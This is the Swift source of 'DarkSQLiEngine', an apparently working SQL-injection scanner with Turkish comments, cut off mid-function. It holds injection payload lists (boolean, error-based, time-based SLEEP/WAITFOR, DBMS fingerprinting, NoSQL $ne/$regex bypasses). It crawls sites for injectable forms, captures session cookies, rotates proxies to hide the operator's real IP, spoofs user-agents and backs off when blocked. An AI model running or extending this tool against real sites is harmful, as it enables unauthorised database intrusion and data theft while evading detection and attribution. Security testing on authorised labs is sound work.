// Sources/DarkSQLiEngine.swift
import Foundation

// MARK: - Modeller

enum SQLiSiddet: String, CaseIterable, Identifiable {
    case hafif = "Hafif"
    case orta = "Orta"
    case agresif = "Agresif"
    var id: String { rawValue }
}

enum SQLiNoktaTuru: String, CaseIterable, Identifiable {
    case get = "GET Parametresi"
    case post = "POST Form"
    case json = "JSON Alanı"
    case xml = "XML Gövdesi"
    case cookie = "Cookie"
    case header = "HTTP Header"
    case path = "URL Path"
    case multipart = "Multipart Form"
    var id: String { rawValue }
}

enum SQLiProxyTuru: String, CaseIterable, Identifiable {
    case http = "HTTP"
    case https = "HTTPS"
    var id: String { rawValue }
}

struct SQLiProxyGirisi: Identifiable, Hashable {
    let id = UUID()
    var tur: SQLiProxyTuru
    var host: String
    var port: Int
    var kullaniciAdi: String
    var parola: String

    var anahtar: String { "\(tur.rawValue)|\(host)|\(port)|\(kullaniciAdi)" }
}

struct SQLiProxyYapilandirma {
    var etkin: Bool = false
    var girisler: [SQLiProxyGirisi] = []
    var rotasyonModu: Bool = true

    static let devreDisi = SQLiProxyYapilandirma()
}

/// Ham metin proxy listesini satır satır ayrıştırır. Geçersiz satırlar atlanır.
/// Desteklenen formatlar:
///   host:port
///   host:port:kullanici:parola
///   host(port)
///   host(port):kullanici:parola
///   http(s)://[kullanici:parola@]host:port
///   http(s)://[kullanici:parola@]host(port)
enum SQLiProxyAyristirici {
    static func listedenAyristir(_ metin: String) -> [SQLiProxyGirisi] {
        metin.split(separator: "\n")
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty && !$0.hasPrefix("#") }
            .compactMap { satiriAyristir($0) }
    }

    static func satiriAyristir(_ satirHam: String) -> SQLiProxyGirisi? {
        var satir = satirHam
        var tur: SQLiProxyTuru = .http

        if satir.lowercased().hasPrefix("https://") {
            tur = .https
            satir = String(satir.dropFirst("https://".count))
        } else if satir.lowercased().hasPrefix("http://") {
            tur = .http
            satir = String(satir.dropFirst("http://".count))
        }

        var kullaniciAdi = ""
        var parola = ""
        if let atIndex = satir.lastIndex(of: "@") {
            let kimlikKismi = String(satir[satir.startIndex..<atIndex])
            satir = String(satir[satir.index(after: atIndex)...])
            let kimlikParcalari = kimlikKismi.split(separator: ":", maxSplits: 1).map(String.init)
            kullaniciAdi = kimlikParcalari.first ?? ""
            parola = kimlikParcalari.count > 1 ? kimlikParcalari[1] : ""
        }

        if let parantezAcIndex = satir.firstIndex(of: "("),
           let parantezKapaIndex = satir.firstIndex(of: ")"),
           parantezAcIndex < parantezKapaIndex {
            let host = String(satir[satir.startIndex..<parantezAcIndex]).trimmingCharacters(in: .whitespaces)
            let portMetni = String(satir[satir.index(after: parantezAcIndex)..<parantezKapaIndex])
            guard let port = Int(portMetni), !host.isEmpty else { return nil }

            if kullaniciAdi.isEmpty {
                let kalan = String(satir[satir.index(after: parantezKapaIndex)...])
                if kalan.hasPrefix(":") {
                    let kimlikParcalari = kalan.dropFirst().split(separator: ":").map(String.init)
                    if kimlikParcalari.count >= 2 {
                        kullaniciAdi = kimlikParcalari[0]
                        parola = kimlikParcalari[1]
                    }
                }
            }
            return SQLiProxyGirisi(tur: tur, host: host, port: port, kullaniciAdi: kullaniciAdi, parola: parola)
        }

        let parcalar = satir.split(separator: ":").map(String.init)
        guard parcalar.count >= 2, let port = Int(parcalar[1]) else { return nil }
        let host = parcalar[0]
        guard !host.isEmpty else { return nil }

        if kullaniciAdi.isEmpty, parcalar.count >= 4 {
            kullaniciAdi = parcalar[2]
            parola = parcalar[3]
        }

        return SQLiProxyGirisi(tur: tur, host: host, port: port, kullaniciAdi: kullaniciAdi, parola: parola)
    }
}

struct SQLiEnjeksiyonNoktasi {
    let ad: String
    let tur: SQLiNoktaTuru
    let orijinalDeger: String
    var kaynakSayfa: String = "" // crawl ile bulunan ek sayfalar için
    /// Aynı form/JSON bağlamındaki DİĞER alanların varsayılan değerleri (crawl ile bulunan formlarda
    /// gizli/CSRF alanları dahil doğru gönderim için kullanılır). Bu alan fuzz EDİLMEZ, sadece
    /// isteğe eşlik eder.
    var kardesAlanlar: [String: String] = [:]
}

struct SQLiHedefYapilandirma {
    var urlMetni: String
    var yontem: String = "GET"
    var postAlanlari: [String: String] = [:]
    var jsonGovdesi: String = ""
    var xmlGovdesi: String = ""
    var cookieler: [String: String] = [:]
    var ekBasliklar: [String: String] = [:]
    var multipartAlanlari: [String: String] = [:]
    var siddet: SQLiSiddet = .orta
    var istekArasiGecikmeMs: UInt64 = 250
    var proxy: SQLiProxyYapilandirma = .devreDisi
    var noktaEszamanlilik: Int = 3
    var otoCerezYakala: Bool = true
    var crawlEtkin: Bool = false
    var azamiCrawlSayfa: Int = 15
    var takipURL: String = ""
}

struct SQLiFinding: Identifiable {
    let id = UUID()
    let parametre: String
    let konum: String
    let tip: String
    let detay: String
    let risk: String
    let dbms: String?
    let payload: String
    var nokta: SQLiEnjeksiyonNoktasi? = nil
}

/// Bir tarama çalıştırmasının (veya devamının) sonucu. Proxy tamamen tükenirse tarama
/// duraklatılır: o ana kadarki bulgular ve test edilememiş noktalar döner, View yeni bir
/// proxy listesi isteyip taramayaDevamEt ile kaldığı yerden devam ettirebilir.
enum SQLiTaramaSonucu {
    case tamamlandi(bulgular: [SQLiFinding])
    case proxyGerekli(suAnaKadarkiBulgular: [SQLiFinding], kalanNoktalar: [SQLiEnjeksiyonNoktasi])
}

/// Tek bir noktanın test sonucu. proxyTukendi, o nokta test edilirken kullanılabilir hiçbir
/// proxy kalmadığını belirtir; bu durumda nokta "bulgu yok" SAYILMAZ, kalanlara eklenir.
private enum SQLiNoktaSonucu {
    case bulgu(SQLiFinding)
    case bulguYok
    case proxyTukendi
}

// MARK: - JSON yol ayrıştırma (iç içe alanlar için)

private enum JSONYolParcasi {
    case anahtar(String)
    case indeks(Int)
}

private func jsonYoluAyristir(_ yol: String) -> [JSONYolParcasi] {
    var sonuc: [JSONYolParcasi] = []
    var mevcutAnahtar = ""
    var i = yol.startIndex
    while i < yol.endIndex {
        let ch = yol[i]
        if ch == "." {
            if !mevcutAnahtar.isEmpty { sonuc.append(.anahtar(mevcutAnahtar)); mevcutAnahtar = "" }
        } else if ch == "[" {
            if !mevcutAnahtar.isEmpty { sonuc.append(.anahtar(mevcutAnahtar)); mevcutAnahtar = "" }
            if let kapanis = yol[i...].firstIndex(of: "]") {
                let indeksMetni = yol[yol.index(after: i)..<kapanis]
                if let indeks = Int(indeksMetni) { sonuc.append(.indeks(indeks)) }
                i = kapanis
            }
        } else {
            mevcutAnahtar.append(ch)
        }
        i = yol.index(after: i)
    }
    if !mevcutAnahtar.isEmpty { sonuc.append(.anahtar(mevcutAnahtar)) }
    return sonuc
}

/// JSON ağacında belirtilen yola (örn. "user.id" veya "items[0].ad") bir değer yazar.
/// Sadece mevcut yapraklara (var olan anahtar/indeks) yazar; yeni anahtar oluşturmaz.
private func jsonYolundaDegerAta(_ kok: inout Any, yol: [JSONYolParcasi], yeniDeger: Any) -> Bool {
    guard !yol.isEmpty else { return false }
    if yol.count == 1 {
        switch yol[0] {
        case .anahtar(let anahtar):
            guard var sozluk = kok as? [String: Any], sozluk[anahtar] != nil else { return false }
            sozluk[anahtar] = yeniDeger
            kok = sozluk
            return true
        case .indeks(let indeks):
            guard var dizi = kok as? [Any], indeks >= 0, indeks < dizi.count else { return false }
            dizi[indeks] = yeniDeger
            kok = dizi
            return true
        }
    }
    switch yol[0] {
    case .anahtar(let anahtar):
        guard var sozluk = kok as? [String: Any], var altDeger = sozluk[anahtar] else { return false }
        guard jsonYolundaDegerAta(&altDeger, yol: Array(yol.dropFirst()), yeniDeger: yeniDeger) else { return false }
        sozluk[anahtar] = altDeger
        kok = sozluk
        return true
    case .indeks(let indeks):
        guard var dizi = kok as? [Any], indeks >= 0, indeks < dizi.count else { return false }
        var altDeger = dizi[indeks]
        guard jsonYolundaDegerAta(&altDeger, yol: Array(yol.dropFirst()), yeniDeger: yeniDeger) else { return false }
        dizi[indeks] = altDeger
        kok = dizi
        return true
    }
}

// MARK: - Proxy kimlik doğrulama

private final class DarkSQLiProxyYetkilendirici: NSObject, URLSessionTaskDelegate {
    let kullaniciAdi: String
    let parola: String

    init(kullaniciAdi: String, parola: String) {
        self.kullaniciAdi = kullaniciAdi
        self.parola = parola
    }

    func urlSession(_ session: URLSession, task: URLSessionTask,
                     didReceive challenge: URLAuthenticationChallenge,
                     completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        let yontem = challenge.protectionSpace.authenticationMethod
        guard challenge.previousFailureCount == 0, !kullaniciAdi.isEmpty,
              yontem == NSURLAuthenticationMethodHTTPBasic ||
              yontem == NSURLAuthenticationMethodNTLM ||
              yontem == NSURLAuthenticationMethodHTTPDigest else {
            completionHandler(.performDefaultHandling, nil)
            return
        }
        let kimlik = URLCredential(user: kullaniciAdi, password: parola, persistence: .forSession)
        completionHandler(.useCredential, kimlik)
    }
}

/// Bir nokta test edilirken kullanılan "yapışkan" oturumu taşır: proxy ölmediği sürece aynı
/// oturum kullanılmaya devam eder (tutarlılık için — bkz. aşağıdaki not). Proxy ölünce bu kutu
/// yeni bir canlı proxy'ye güncellenir. tukendiMi, tüm proxy'lerin tükendiğini işaretler.
/// @unchecked Sendable: bu sınıfın tüm okuma/yazmaları SADECE DarkSQLiEngine actor'ının
/// izole edilmiş metodları içinde yapılır (actor tüm erişimleri serileştirir), bu yüzden
/// Task sınırları arasında taşınması güvenlidir.
private final class SQLiOturumKutusu: @unchecked Sendable {
    var oturum: URLSession
    var giris: SQLiProxyGirisi?
    var tukendiMi: Bool = false
    init(oturum: URLSession, giris: SQLiProxyGirisi?) {
        self.oturum = oturum
        self.giris = giris
    }
}

// MARK: - Motor

actor DarkSQLiEngine {

    private let azamiGovdeBayt = 3_000_000

    private let kullaniciAjanlari = [
        "DarkTools-SQLi/2.3",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko)",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)"
    ]

    private let hataImzalari: [(desen: String, dbms: String)] = [
        ("sql syntax", "MySQL/MariaDB"),
        ("mysql_fetch", "MySQL"),
        ("you have an error in your sql", "MySQL"),
        ("warning: mysql", "MySQL"),
        ("unclosed quotation mark", "SQL Server"),
        ("sqlite3::", "SQLite"),
        ("postgresql", "PostgreSQL"),
        ("ora-01756", "Oracle"),
        ("ora-00933", "Oracle"),
        ("odbc sql server driver", "SQL Server"),
        ("microsoft sql native client", "SQL Server"),
        ("sqlstate", "Genel SQL"),
        ("pg_query", "PostgreSQL"),
        ("mysqli_", "MySQL"),
        ("supplied argument is not a valid mysql", "MySQL"),
        ("syntax error at or near", "PostgreSQL"),
        ("unterminated quoted string", "SQLite/Genel"),
        ("quoted string not properly terminated", "Oracle"),
        ("sql command not properly ended", "Oracle"),
        ("npgsql.", "PostgreSQL"),
        ("sqlexception", "Genel SQL"),
        ("sqlcode", "DB2"),
        ("db2 sql error", "DB2"),
        ("com.ibm.db2", "DB2"),
        ("dynamic sql error", "Firebird"),
        ("firebird", "Firebird"),
        ("microsoft access driver", "MS Access"),
        ("odbc microsoft access", "MS Access"),
        ("syntax error in query expression", "MS Access"),
        ("informix odbc driver", "Informix"),
        ("com.informix.jdbc", "Informix"),
        ("sybase message", "Sybase"),
        ("sybase.*server message", "Sybase")
    ]

    private let hataPayloadlari = ["'", "\"", "' OR '1'='1", "\"--", "' OR 1=1--", "'))", "';", "`"]

    private let zamanPayloadlari: [(dbms: String, payload: String)] = [
        ("MySQL/MariaDB", "' OR SLEEP(6)-- -"),
        ("PostgreSQL", "'; SELECT pg_sleep(6)-- -"),
        ("SQL Server", "'; WAITFOR DELAY '0:0:6'-- -"),
        ("Oracle", "' OR 1=DBMS_LOCK.SLEEP(6)-- -")
    ]
    private let zamanEsigiSaniye: Double = 5.0

    private let dbmsFingerprintPayloadlari: [(dbms: String, payload: String)] = [
        ("MySQL/MariaDB", "' AND @@version IS NOT NULL-- -"),
        ("PostgreSQL", "' AND version() IS NOT NULL-- -"),
        ("SQL Server", "' AND @@version IS NOT NULL-- -"),
        ("Oracle", "' AND (SELECT banner FROM v$version WHERE rownum=1) IS NOT NULL-- -")
    ]

    private let noSqlPayloadlari: [(ad: String, deger: Any)] = [
        ("$ne bypass", ["$ne": NSNull()]),
        ("$gt bypass", ["$gt": ""]),
        ("$regex bypass", ["$regex": ".*"])
    ]

    private var dogrulanmisProxyler: [SQLiProxyGirisi] = []
    private var oturumOnbellek: [String: URLSession] = [:]
    private var yetkilendiriciOnbellek: [String: DarkSQLiProxyYetkilendirici] = [:]
    private var ardArdaEngellenmeSayisi: Int = 0

    private func oturumGetir(_ giris: SQLiProxyGirisi) -> URLSession {
        if let mevcut = oturumOnbellek[giris.anahtar] { return mevcut }

        let yapi = URLSessionConfiguration.ephemeral
        yapi.timeoutIntervalForRequest = 20

        // ÖNEMLİ (güvenlik düzeltmesi): hem HTTP hem HTTPS için proxy'yi etkinleştiriyoruz.
        // Eskiden sadece girişin şemasına (http:// / https://) göre tek taraf açılıyordu;
        // bu durumda ör. "host:port" (şemasız) girilen bir proxy sadece HTTP sayılıyor ve
        // https hedeflere giden istekler proxy'den geçmeden doğrudan gidip gerçek IP'yi
        // sızdırabiliyordu. Artık proxy girişi ne olursa olsun her iki şema da kapsanıyor.
        let proxySozlugu: [AnyHashable: Any] = [
            "HTTPEnable": true,
            "HTTPProxy": giris.host,
            "HTTPPort": giris.port,
            "HTTPSEnable": true,
            "HTTPSProxy": giris.host,
            "HTTPSPort": giris.port
        ]
        yapi.connectionProxyDictionary = proxySozlugu

        let yeniOturum: URLSession
        if !giris.kullaniciAdi.isEmpty {
            let yeniYetkilendirici = DarkSQLiProxyYetkilendirici(kullaniciAdi: giris.kullaniciAdi, parola: giris.parola)
            yetkilendiriciOnbellek[giris.anahtar] = yeniYetkilendirici
            yeniOturum = URLSession(configuration: yapi, delegate: yeniYetkilendirici, delegateQueue: nil)
        } else {
            yeniOturum = URLSession(configuration: yapi, delegate: nil, delegateQueue: nil)
        }
        oturumOnbellek[giris.anahtar] = yeniOturum
        return yeniOturum
    }

    /// Proxy etkinse ve `haric` kümesinde olmayan (yani bu tur için henüz denenmemiş) canlı bir
    /// proxy varsa onu döner. Proxy kapalıysa her zaman paylaşılan (doğrudan) oturumu döner.
    /// Tüm proxy'ler denenmiş/ölmüşse nil döner — bu, "proxy havuzu tükendi" anlamına gelir.
    private func sonrakiCanliOturum(yapilandirma: SQLiHedefYapilandirma, haric: Set<String>) -> (oturum: URLSession, giris: SQLiProxyGirisi?)? {
        guard yapilandirma.proxy.etkin else { return (.shared, nil) }
        let kalanlar = dogrulanmisProxyler.filter { !haric.contains($0.anahtar) }
        guard !kalanlar.isEmpty else { return nil }
        let secilen = yapilandirma.proxy.rotasyonModu
            ? (kalanlar.randomElement() ?? kalanlar[0])
            : kalanlar[0]
        return (oturumGetir(secilen), secilen)
    }

    /// Bir proxy'nin artık yanıt vermediğini (öldüğünü) işaretler: doğrulanmış proxy havuzundan
    /// ve oturum/yetkilendirme önbelleklerinden kalıcı olarak çıkarır, böylece bu taramanın
    /// geri kalanında bir daha seçilmez.
    private func proxyOluIsaretle(_ giris: SQLiProxyGirisi?) {
        guard let giris else { return }
        dogrulanmisProxyler.removeAll { $0.anahtar == giris.anahtar }
        oturumOnbellek.removeValue(forKey: giris.anahtar)
        yetkilendiriciOnbellek.removeValue(forKey: giris.anahtar)
    }

    private func hamVeriGetir(_ istek: URLRequest, oturum: URLSession) async throws -> (Data, HTTPURLResponse) {
        let (veri, yanit) = try await oturum.data(for: istek)
        guard let http = yanit as? HTTPURLResponse else { throw URLError(.badServerResponse) }
        return (veri, http)
    }

    /// YENİ (proxy dayanıklılığı): Bir proxy bağlantısı ortasında ölürse (timeout, bağlantı
    /// reddi, DNS hatası vb.), bu fonksiyon otomatik olarak doğrulanmış listedeki BAŞKA canlı
    /// bir proxy'ye geçip aynı isteği tekrar dener — kullanıcı hiçbir şey yapmadan tarama devam
    /// eder. Proxy kapalıysa (doğrudan bağlantı), bir hata proxy sorunu değil hedefin kendisine
    /// ulaşılamadığı anlamına gelir; bu durumda proxy değiştirmeye çalışmaz, sadece nil döner.
    /// Doğrulanmış TÜM proxy'ler bu nokta için denenip tükenirse kutu.tukendiMi = true
    /// işaretlenir; bunu gören üst katman (noktayiTestEt → noktalariTara) taramayı tüm nokta
    /// bazında duraklatıp kullanıcıdan yeni bir proxy listesi ister.
    private func dayanikliVeriGetir(_ istek: URLRequest, kutu: SQLiOturumKutusu,
                                     yapilandirma: SQLiHedefYapilandirma) async -> (Data, HTTPURLResponse)? {
        var denenmisler = Set<String>()
        if let g = kutu.giris { denenmisler.insert(g.anahtar) }

        while true {
            do {
                return try await hamVeriGetir(istek, oturum: kutu.oturum)
            } catch {
                guard yapilandirma.proxy.etkin else { return nil }
                proxyOluIsaretle(kutu.giris)
                guard let yeni = sonrakiCanliOturum(yapilandirma: yapilandirma, haric: denenmisler) else {
                    kutu.tukendiMi = true
                    return nil
                }
                kutu.oturum = yeni.oturum
                kutu.giris = yeni.giris
                if let g = yeni.giris { denenmisler.insert(g.anahtar) }
            }
        }
    }

    private func proxyListesiniDogrula(girisler: [SQLiProxyGirisi], hedefURL: String,
                                        ilerleme: @escaping (String) -> Void) async -> [SQLiProxyGirisi] {
        guard let url = URL(string: hedefURL) else { return [] }
        var calisanlar: [SQLiProxyGirisi] = []

        for (index, giris) in girisler.enumerated() {
            ilerleme("Proxy doğrulanıyor (\(index + 1)/\(girisler.count)): \(giris.host):\(giris.port)")
            let oturum = oturumGetir(giris)
            var istek = URLRequest(url: url)
            // DÜZELTME: HEAD yerine GET kullanılıyor. Birçok test hedefi (ör. TryHackMe
            // lab'ları) HEAD metoduna düzgün yanıt vermiyor / bağlantıyı reddediyor; bu
            // yüzden gerçekte çalışan proxy'ler bile "çalışmıyor" sayılıp eleniyordu.
            istek.httpMethod = "GET"
            istek.timeoutInterval = 8
            do {
                let (_, yanit) = try await oturum.data(for: istek)
                if (yanit as? HTTPURLResponse) != nil {
                    calisanlar.append(giris)
                }
            } catch {
                continue
            }
        }
        return calisanlar
    }

    private func oturumCerezleriniYakala(hedefURL: String, yapilandirma: SQLiHedefYapilandirma) async -> [String: String] {
        guard let url = URL(string: hedefURL) else { return [:] }
        guard let secim = sonrakiCanliOturum(yapilandirma: yapilandirma, haric: []) else { return [:] }
        var istek = URLRequest(url: url)
        istek.httpMethod = "GET"
        istek.timeoutInterval = 10
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.3", forHTTPHeaderField: "User-Agent")
        for (ad, deger) in yapilandirma.ekBasliklar { istek.setValue(deger, forHTTPHeaderField: ad) }

        guard let (_, yanit) = try? await secim.oturum.data(for: istek),
              let httpYanit = yanit as? HTTPURLResponse,
              let setCookie = httpYanit.allHeaderFields["Set-Cookie"] as? String else { return [:] }

        let cerezler = HTTPCookie.cookies(withResponseHeaderFields: ["Set-Cookie": setCookie], for: url)
        var sonuc: [String: String] = [:]
        for cerez in cerezler { sonuc[cerez.name] = cerez.value }
        return sonuc
    }

    private func adaptifGecikmeCarpani() -> UInt64 {
        switch ardArdaEngellenmeSayisi {
        case 0: return 1
        case 1...2: return 2
        case 3...5: return 4
        default: return 8
        }
    }

    private func durumKoduIzle(_ durumKodu: Int) {
        if durumKodu == 429 || durumKodu == 403 {
            ardArdaEngellenmeSayisi += 1
        } else {
            ardArdaEngellenmeSayisi = 0
        }
    }

    /// İki HTTP gövdesini karşılaştırır. Tam byte eşitliği yerine normalize edilmiş benzerlik
    /// kullanır: rakamları tekilleştirir (zaman damgası/CSRF/rastgele ID gürültüsünü azaltmak
    /// için), uzunluk oranına bakar ve baş/son örnekleri karşılaştırır. Bu, dinamik içerikli
    /// sayfalarda byte-sayısı karşılaştırmasının kaçırdığı gerçek zafiyetleri yakalamaya yardımcı olur.
    private func govdeBenzerMi(_ a: String, _ b: String) -> Bool {
        if a == b { return true }
        func normalize(_ s: String) -> String {
            var sonuc = ""
            sonuc.reserveCapacity(s.count)
            for ch in s { sonuc.append(ch.isNumber ? "#" : ch) }
            return sonuc
        }
        let na = normalize(a)
        let nb = normalize(b)
        if na == nb { return true }
        let uzunlukOrani = Double(min(na.count, nb.count)) / Double(max(na.count, nb.count, 1))
        guard uzunlukOrani >= 0.95 else { return false }
        let ornekUzunluk = min(400, na.count, nb.count)
        guard ornekUzunluk > 0 else { return true }
        let basA = String(na.prefix(ornekUzunluk)); let basB = String(nb.prefix(ornekUzunluk))
        let sonA = String(na.suffix(ornekUzunluk)); let sonB = String(nb.suffix(ornekUzunluk))
        return basA == basB && sonA == sonB
    }

    // MARK: - Site tarama (crawl) — link + form keşfi, aynı domain

    private func sayfaHTMLGetir(_ url: URL, yapilandirma: SQLiHedefYapilandirma) async -> String? {
        guard let secim = sonrakiCanliOturum(yapilandirma: yapilandirma, haric: []) else { return nil }
        var istek = URLRequest(url: url)
        istek.httpMethod = "GET"
        istek.timeoutInterval = 10
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.3", forHTTPHeaderField: "User-Agent")
        guard let (veri, _) = try? await secim.oturum.data(for: istek) else { return nil }
        return String(data: veri, encoding: .utf8)
    }

    private func sayfadakiLinkleriCikar(_ html: String, taban: URL) -> [URL] {
        var sonuc: [URL] = []
        let desen = try? NSRegularExpression(pattern: "href\\s*=\\s*[\"']([^\"']+)[\"']", options: .caseInsensitive)
        let aralik = NSRange(html.startIndex..., in: html)
        desen?.enumerateMatches(in: html, range: aralik) { eslesme, _, _ in
            guard let eslesme, eslesme.numberOfRanges == 2,
                  let href = Range(eslesme.range(at: 1), in: html) else { return }
            let hamLink = String(html[href])
            if hamLink.hasPrefix("javascript:") || hamLink.hasPrefix("mailto:") || hamLink.hasPrefix("#") { return }
            if let cozulenURL = URL(string: hamLink, relativeTo: taban)?.absoluteURL {
                sonuc.append(cozulenURL)
            }
        }
        return sonuc
    }

    private func oznitelikDegeriCikar(_ etiket: String, isim: String) -> String? {
        guard let desen = try? NSRegularExpression(pattern: "\\b\(isim)\\s*=\\s*[\"']([^\"']*)[\"']", options: .caseInsensitive) else { return nil }
        let aralik = NSRange(etiket.startIndex..., in: etiket)
        guard let eslesme = desen.firstMatch(in: etiket, range: aralik), eslesme.numberOfRanges == 2,
              let r = Range(eslesme.range(at: 1), in: etiket) else { return nil }
        return String(etiket[r])
    }

    /// Sayfadaki <form> bloklarını ayrıştırır: action/method ve <input> alanlarını (ad, değer,
    /// fuzz edilip edilemeyeceği) çıkarır. select/textarea desteklenmiyor (bilinen sınırlama).
    private func sayfadakiFormlariCikar(_ html: String, taban: URL)
        -> [(aksiyonURL: URL, yontem: String, alanlar: [(ad: String, deger: String, fuzzlanabilir: Bool)])] {
        var sonuc: [(aksiyonURL: URL, yontem: String, alanlar: [(ad: String, deger: String, fuzzlanabilir: Bool)])] = []
        guard let formDeseni = try? NSRegularExpression(pattern: "<form\\b[^>]*>(.*?)</form>",
                                                         options: [.caseInsensitive, .dotMatchesLineSeparators]) else { return sonuc }
        let aralikTum = NSRange(html.startIndex..., in: html)
        let formEslesmeleri = formDeseni.matches(in: html, range: aralikTum)

        for eslesme in formEslesmeleri {
            guard eslesme.numberOfRanges == 2,
                  let acilisAraligi = Range(eslesme.range(at: 0), in: html),
                  let govdeAraligi = Range(eslesme.range(at: 1), in: html) else { continue }
            let tamBlok = String(html[acilisAraligi])
            guard let acilisKapanis = tamBlok.firstIndex(of: ">") else { continue }
            let acilisEtiketi = String(tamBlok[tamBlok.startIndex...acilisKapanis])
            let formGovdesi = String(html[govdeAraligi])

            let aksiyon = oznitelikDegeriCikar(acilisEtiketi, isim: "action") ?? ""
            let yontem = (oznitelikDegeriCikar(acilisEtiketi, isim: "method") ?? "GET").uppercased()
            guard let aksiyonURL = (aksiyon.isEmpty ? taban : URL(string: aksiyon, relativeTo: taban)?.absoluteURL) else { continue }

            var alanlar: [(ad: String, deger: String, fuzzlanabilir: Bool)] = []
            if let girisDeseni = try? NSRegularExpression(pattern: "<input\\b[^>]*>", options: .caseInsensitive) {
                let aralikForm = NSRange(formGovdesi.startIndex..., in: formGovdesi)
                for girisEslesme in girisDeseni.matches(in: formGovdesi, range: aralikForm) {
                    guard let r = Range(girisEslesme.range, in: formGovdesi) else { continue }
                    let girisEtiketi = String(formGovdesi[r])
                    guard let ad = oznitelikDegeriCikar(girisEtiketi, isim: "name") else { continue }
                    let turDegeri = oznitelikDegeriCikar(girisEtiketi, isim: "type")?.lowercased() ?? "text"
                    guard turDegeri != "submit", turDegeri != "button", turDegeri != "reset",
                          turDegeri != "file", turDegeri != "image" else { continue }
                    let varsayilan = oznitelikDegeriCikar(girisEtiketi, isim: "value")
                        ?? (turDegeri == "checkbox" || turDegeri == "radio" ? "" : "1")
                    alanlar.append((ad: ad, deger: varsayilan, fuzzlanabilir: turDegeri != "hidden"))
                }
            }
            guard !alanlar.isEmpty else { continue }
            sonuc.append((aksiyonURL: aksiyonURL, yontem: yontem, alanlar: alanlar))
        }
        return sonuc
    }

    /// Hedefle aynı host üzerindeki sayfaları keşfeder: sorgu parametreli sayfaları ve POST
    /// formlarındaki alanları döndürür. azamiSayfa sınırına kadar her link için sayfa HTML'i
    /// indirilir (form keşfi için gerekli); bu yüzden crawl açıkken, önceki sürüme göre daha
    /// fazla istek atılır — azami sayfa sayısı ile sınırlıdır.
    func siteyiTara(baslangicURL: String, azamiSayfa: Int, yapilandirma: SQLiHedefYapilandirma,
                     ilerleme: @escaping (String) -> Void) async -> (parametreliSayfalar: [String], formNoktalari: [SQLiEnjeksiyonNoktasi]) {
        guard let baslangic = URL(string: baslangicURL), let baslangicHost = baslangic.host else { return ([], []) }
        ilerleme("Site taranıyor (crawl)...")

        guard let anaHTML = await sayfaHTMLGetir(baslangic, yapilandirma: yapilandirma) else { return ([], []) }
        let bulunanLinkler = sayfadakiLinkleriCikar(anaHTML, taban: baslangic)

        var gorulenler = Set<String>([baslangic.absoluteString])
        var sorguParametreliSayfalar: [String] = []
        var formNoktalari: [SQLiEnjeksiyonNoktasi] = []

        func formlariEkle(_ html: String, taban: URL) {
            for form in sayfadakiFormlariCikar(html, taban: taban) {
                guard form.yontem == "POST" else { continue } // GET formları query-item taramasıyla zaten kapsanıyor
                let tumAlanlar = Dictionary(uniqueKeysWithValues: form.alanlar.map { ($0.ad, $0.deger) })
                for alan in form.alanlar where alan.fuzzlanabilir {
                    formNoktalari.append(SQLiEnjeksiyonNoktasi(ad: alan.ad, tur: .post, orijinalDeger: alan.deger,
                                                                kaynakSayfa: form.aksiyonURL.absoluteString,
                                                                kardesAlanlar: tumAlanlar))
                }
            }
        }

        formlariEkle(anaHTML, taban: baslangic)

        for link in bulunanLinkler {
            if sorguParametreliSayfalar.count >= azamiSayfa { break }
            guard link.host == baslangicHost else { continue }
            guard !gorulenler.contains(link.absoluteString) else { continue }
            gorulenler.insert(link.absoluteString)

            if let bilesenler = URLComponents(url: link, resolvingAgainstBaseURL: false),
               let sorgular = bilesenler.queryItems, !sorgular.isEmpty {
                sorguParametreliSayfalar.append(link.absoluteString)
            }

            if let html = await sayfaHTMLGetir(link, yapilandirma: yapilandirma) {
                formlariEkle(html, taban: link)
            }
        }

        ilerleme("Crawl tamamlandı: \(sorguParametreliSayfalar.count) parametreli sayfa, \(formNoktalari.count) form alanı bulundu.")
        return (sorguParametreliSayfalar, formNoktalari)
    }

    // MARK: - Ana akış

    func taramayiBaslat(yapilandirma girisYapilandirma: SQLiHedefYapilandirma,
                         ilerleme: @escaping (String) -> Void) async -> SQLiTaramaSonucu {
        var yapilandirma = girisYapilandirma
        dogrulanmisProxyler = []
        oturumOnbellek = [:]
        yetkilendiriciOnbellek = [:]
        ardArdaEngellenmeSayisi = 0

        if yapilandirma.proxy.etkin {
            guard !yapilandirma.proxy.girisler.isEmpty else {
                ilerleme("veri yok (proxy etkin ama liste boş, gerçek IP'yi korumak için tarama başlatılmadı)")
                return .tamamlandi(bulgular: [])
            }
            ilerleme("Proxy listesi doğrulanıyor (gerçek IP korunuyor)...")
            dogrulanmisProxyler = await proxyListesiniDogrula(
                girisler: yapilandirma.proxy.girisler,
                hedefURL: yapilandirma.urlMetni,
                ilerleme: ilerleme
            )
            guard !dogrulanmisProxyler.isEmpty else {
                ilerleme("veri yok (listedeki hiçbir proxy çalışmadı, gerçek IP'yi korumak için tarama başlatılmadı)")
                return .tamamlandi(bulgular: [])
            }
            ilerleme("\(dogrulanmisProxyler.count)/\(yapilandirma.proxy.girisler.count) proxy çalışıyor, tarama başlıyor.")
        }

        if yapilandirma.otoCerezYakala {
            let yakalanan = await oturumCerezleriniYakala(hedefURL: yapilandirma.urlMetni, yapilandirma: yapilandirma)
            if !yakalanan.isEmpty {
                for (ad, deger) in yakalanan where yapilandirma.cookieler[ad] == nil {
                    yapilandirma.cookieler[ad] = deger
                }
                ilerleme("\(yakalanan.count) çerez oturumdan otomatik yakalandı.")
            }
        }

        guard let temelBilesenler = URLComponents(string: yapilandirma.urlMetni) else { return .tamamlandi(bulgular: []) }

        var noktalar: [SQLiEnjeksiyonNoktasi] = []

        if let sorgular = temelBilesenler.queryItems {
            for s in sorgular {
                noktalar.append(SQLiEnjeksiyonNoktasi(ad: s.name, tur: .get, orijinalDeger: s.value ?? "1", kaynakSayfa: yapilandirma.urlMetni))
            }
        }

        let yolParcalari = temelBilesenler.path.split(separator: "/").map(String.init)
        for (i, parca) in yolParcalari.enumerated() {
